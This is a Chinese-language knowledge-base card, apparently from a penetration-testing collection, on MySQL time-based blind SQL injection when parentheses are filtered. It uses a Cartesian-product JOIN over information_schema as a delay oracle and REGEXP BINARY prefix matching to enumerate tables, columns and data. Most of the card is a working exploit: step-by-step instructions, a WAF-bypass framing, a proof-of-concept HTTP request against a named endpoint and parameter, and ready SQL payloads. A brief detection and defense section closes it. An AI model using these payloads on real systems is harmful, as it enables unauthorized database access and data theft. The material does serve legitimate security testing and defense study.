---
id: web-generic-sqli-paren-filter-cartesian-union-where-blind
title: 小括号被过滤时用笛卡尔积 JOIN 构造无 IF 延时盲注，逐字符枚举库表列
type: scenario
domain: web
path: web/generic/sqli
technique: cartesian-product-time-blind-sqli
tags:
- sqli
- mysql
- blind
- time-based
- cartesian-product
- waf-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V918
  verified_at: '2026-11-17T18:37:13+08:00'
  notes: 已对照 content.md 与 7 张图核对：suitid 延时注入、小括号被剔除（报错 sleep88）、三表 JOIN 的 where 1=1/1=2 时间 oracle、regexp binary 前缀遍历列名/表名、join 业务表取名（5kcrm_user.name）均与原文一致；本卡 UNION+WHERE 构造与既有 IF()+LIKE 笛卡尔积卡（web-generic-sqli-cartesian-product-time-blind）触发条件与 payload 结构不同，非同一条链；原文未给完整自动化脚本，confidence=medium 恰当；查询表名用 columns.table_name 为原文同法延伸。未验证点：未在本机复跑该注入；frontmatter 无 sources/source_url；技术卡无产品版本。
url: /docs/web/generic/sqli/web-generic-sqli-paren-filter-cartesian-union-where-blind/
draft: false
kb_aliases:
- 小括号过滤注入
- 无 IF 笛卡尔积盲注
- 笛卡尔积延时盲注
- regexp binary 前缀判断
---

## 一句话结论

注入点过滤小括号导致 `SLEEP()`、`IF()`、`SUBSTR()` 等函数全部不可用时，可用 `UNION SELECT ... FROM information_schema.tables a JOIN information_schema.columns b JOIN information_schema.columns c WHERE <条件>` 让条件成立时展开巨量笛卡尔积产生可观测延时、条件不成立时快速返回，再用 `REGEXP BINARY '^前缀'` 逐字符枚举列名、表名与数据。

## 原理

- 小括号过滤使 MySQL 内置函数调用无法书写，常规 `IF(cond,SLEEP(5),0)`、`SUBSTR(...)` 全部失效，时间盲注需要新的“耗时操作 + 条件”载体。
- `information_schema.columns` 行数远大于业务表，三表交叉连接在条件允许返回行时会实际构造并处理巨大的中间结果，响应时间显著变长；条件为常量假（`1=2`）时优化器可直接判定结果为空、跳过连接，响应很快。
- 把判断条件放进连接查询的 `WHERE`：`WHERE b.column_name REGEXP BINARY '^addd'`，命中则参与连接的行产生输出并延时，未命中则快速返回，形成布尔时间 oracle。
- `REGEXP BINARY` 做大小写敏感的前缀匹配，替代被禁用的 `SUBSTR`/`LIKE` 前缀比较；`#` 截断原查询剩余部分。
- UNION 前半段用业务表列数占位（本例 8 列），后半段从 information_schema 取 `column_name`，保证列数匹配。

## 触发条件

- MySQL 注入点过滤小括号（或函数调用整体不可用），但 `UNION`、`JOIN`、`WHERE`、`REGEXP`、`information_schema` 可用。
- 数据库账号可读 `information_schema`（MySQL 默认允许）。
- 笛卡尔积耗时明显高于网络抖动，响应时间可观测、可重复。

## 利用步骤

1. 用报错或布尔差异确认注入点，并确认 `sleep(88)` 被改写/过滤（报错中 `sleep88` 说明括号被剔除）。
2. 测基线：`... union select 1,2,3,4,5,6,7,8 from information_schema.tables a join information_schema.columns b join information_schema.columns c where 1=1#` 观察延时，`where 1=2#` 观察快速返回。
3. 枚举列名：把条件改为 `b.column_name regexp binary '^候选前缀'`，逐字符遍历（命中延时、未命中不延时），拼出全部列名。
4. 枚举表名：同样用 `a.table_name`（或 columns 表的 `table_name`）做前缀匹配。
5. 取数据：把业务表 join 进查询，条件用目标列 `regexp '^候选'` 判断值前缀，逐字符遍历。

## PoC

```http
POST /techan/dialog_calendar HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

containdiv=inputdate&month=12&suitid=1 union select 1,2,3,4,5,6,7,b.column_name from information_schema.tables a join information_schema.columns b join information_schema.columns c where 1=1#&year=2020
```

```sql
-- 列名前缀判断（命中延时）
select * from biz_table union select 1,2,3,4,5,6,7,b.column_name
from information_schema.columns b
where b.column_name regexp binary '^add';

-- 表名前缀判断
select * from biz_table union select 1,2,3,4,5,6,7,b.table_name
from information_schema.columns b
where b.table_name regexp binary '^user';
```

## 变体与关联

- 关联：[[web-generic-sqli-cartesian-product-time-blind]]（同样以笛卡尔积耗时做 oracle，但用 `IF(条件, 笛卡尔积, 1)` + `LIKE`，依赖小括号；本卡针对小括号被整体过滤、只能把条件放进 JOIN 的 WHERE 的场景）。
- 变体：条件也可用 `IN`、`BETWEEN`、`STRCMP` 等无括号可写的表达式；`REGEXP BINARY` 可换 `LIKE BINARY`（若 LIKE 未被过滤）。
- 边界：延时依赖优化器与数据量，稳定性弱于 SLEEP，需先校准表数量与阈值；`WHERE` 条件若被优化器提前剪枝可能不触发延时。

## 检测与防御

- 检测：请求体出现 `information_schema`、多表逗号/JOIN 交叉、`regexp binary`、`where 1=1/1=2` 等组合；同一参数高频请求且响应时间呈阶梯差。
- 防御：参数化查询；数据库账号最小权限并限制 information_schema 读取；WAF 拦截异常多表交叉与 information_schema 关键字；请求超时与频率限制。
